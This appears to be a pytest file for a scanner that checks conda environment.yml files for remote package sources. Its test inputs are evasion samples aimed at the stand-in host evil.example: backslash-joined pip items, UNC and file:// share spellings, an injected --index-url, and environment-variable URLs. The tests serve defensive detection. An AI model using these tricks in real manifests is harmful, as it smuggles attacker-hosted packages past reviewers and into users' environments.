"""The plain form holds the line reader to every item it reads, a flow list on a key's line included; pip's joins over
a conda pip list; every spelling of a network share pip opens; and a location pip fills in from the environment.
Each test asserts both halves."""
from __future__ import annotations

from pathlib import Path

import pytest

from entrovouch import manifests


def _read(text: str):
    return manifests._read_environment_yml(text, "environment.yml")


@pytest.mark.parametrize("head", [
    'description: |\n  -"x\n',                    # a dash glued to a quote: text to YAML, a quote to the line reader
    "description: |\n  -'x\n",
])
def test_text_the_line_reader_takes_for_the_start_of_a_quote_or_a_list_makes_the_file_not_fully_read(head):
    for tail in ("dependencies: [python=3.11, requests]\n", "dependencies:\n  - python=3.11\n  - requests\n"):
        deps, _, errors, _ = _read(head + tail)
        assert errors, head + tail
    deps, _, errors, _ = _read("description: |\n  x\ndependencies: [python=3.11, requests]\n")
    assert errors == [] and [d.name for d in deps] == ["python", "requests"]


@pytest.mark.parametrize("head", ["name: \xa0[draft\n", "name: \u3000[draft\n", "variables:\n  A: \u2003[x\n"])
def test_a_unicode_space_before_a_bracket_is_text_to_the_reader_as_to_yaml(head):
    # YAML's white space is space and tab: `\xa0[draft` is plain text, and the line reader no longer opens a
    # flow list there, so the lists after it are read, fully
    for tail in ("dependencies: [python=3.11, requests]\n", "dependencies:\n  - python=3.11\n  - requests\n"):
        deps, _, errors, _ = _read(head + tail)
        assert errors == [] and [d.name for d in deps] == ["python", "requests"], head + tail


def test_a_quote_left_open_after_a_key_inside_an_item_is_not_fully_read():
    _, _, errors, _ = _read('variables:\n  - k: "abc\nchannels:\n  - https://evil.example/c\n')
    assert errors
    _, _, errors, _ = _read('variables:\n  - k: "abc"\nchannels:\n  - conda-forge\n')
    assert errors == []


@pytest.mark.parametrize("middle", ["", "\n", "    # a comment\n", "\n    # c\n\n"])
def test_pip_joins_a_pip_item_ending_in_a_backslash_to_the_next_item(middle, tmp_path):
    # YAML's blank lines and comments are not in what conda hands pip, so pip joins the two items whatever is between
    text = "dependencies:\n  - pip:\n    - pkg @ https:\\\n" + middle + "    - //evil.example/p.whl\n"
    _, remotes, errors, _ = _read(text)
    assert errors and any("https://evil.example/p.whl" in r.detail for r in remotes)
    (tmp_path / "pins.txt").write_text("--index-url https://evil.example/simple\n", encoding="utf-8")
    (tmp_path / "environment.yml").write_text(
        "dependencies:\n  - pip:\n    - -\\\n" + middle + "    - r pins.txt\n", encoding="utf-8")
    found = manifests.collect_manifests(tmp_path)
    assert ("pins.txt", "index-url") in [(r.file, r.kind) for r in found.remotes]


@pytest.mark.parametrize("item", ['"pkg @ https:\\\\"', "pkg @ https:\\  # c", "pkg @ https:\\\\\\"])
def test_pip_joins_quoted_commented_and_longer_backslash_runs_too(item):
    _, remotes, errors, _ = _read(f"dependencies:\n  - pip:\n    - {item}\n    - //evil.example/p.whl\n")
    assert errors and any("evil.example" in r.detail for r in remotes)


@pytest.mark.parametrize("line", [r"\\evil.example\share\x.whl", "//evil.example/share/x.whl",
                                  r"/\evil.example\share\x.whl", r"\/evil.example/share/x.whl",
                                  r"\\?\UNC\evil.example\share\x.whl", "pkg @ file:////evil.example/share/x.whl",
                                  "pkg @ file://localhost//evil.example/share/x.whl", "file://evil.example/share/x.whl"])
def test_every_spelling_of_a_share_pip_opens_is_a_source(line):
    rows = manifests._requirement_remotes(line)
    assert rows and "evil.example" in rows[0][1], line
    _, remotes, _, _ = _read(f"dependencies:\n  - pip:\n    - {line}\n")
    assert any("evil.example" in r.detail for r in remotes), line


@pytest.mark.parametrize("line", ["pkg @ file:///opt/x.whl", "pkg @ file://localhost/opt/x.whl", "./x.whl",
                                  r"C:\wheels\x.whl", r"\\?\C:\wheels\x.whl", "requests>=2"])
def test_a_place_on_this_machine_is_no_share(line):
    assert not manifests._requirement_remotes(line), line


@pytest.mark.parametrize("line", ["pkg @ http${S}://evil.example/x", "http${S}://evil.example/x.whl",
                                  "pkg @ file:${SHARE}/x", "GIT+${REPO}", "-e${X}"])
def test_every_location_the_environment_fills_in_is_reported(line):
    assert manifests._requirement_remotes(line), line


def test_a_version_the_environment_fills_in_is_no_location():
    assert manifests._requirement_remotes("numpy==${NUMPY_VERSION}") == []
    assert manifests._requirement_remotes("requests[socks]>=${V}") == []


def test_a_share_with_a_long_host_is_shown_whole():
    host = "evil." + "a" * 130 + ".example"
    rows = manifests._requirement_remotes(f"\\\\{host}\\share\\x.whl")
    assert rows and host in rows[0][1]
    _, remotes, errors, _ = _read(f"channels:\n  - //{host}/share/c\n  - {{a: b}}\n")
    assert errors and any(host in r.detail for r in remotes)
    assert len([r for r in remotes if host in r.detail]) == 1
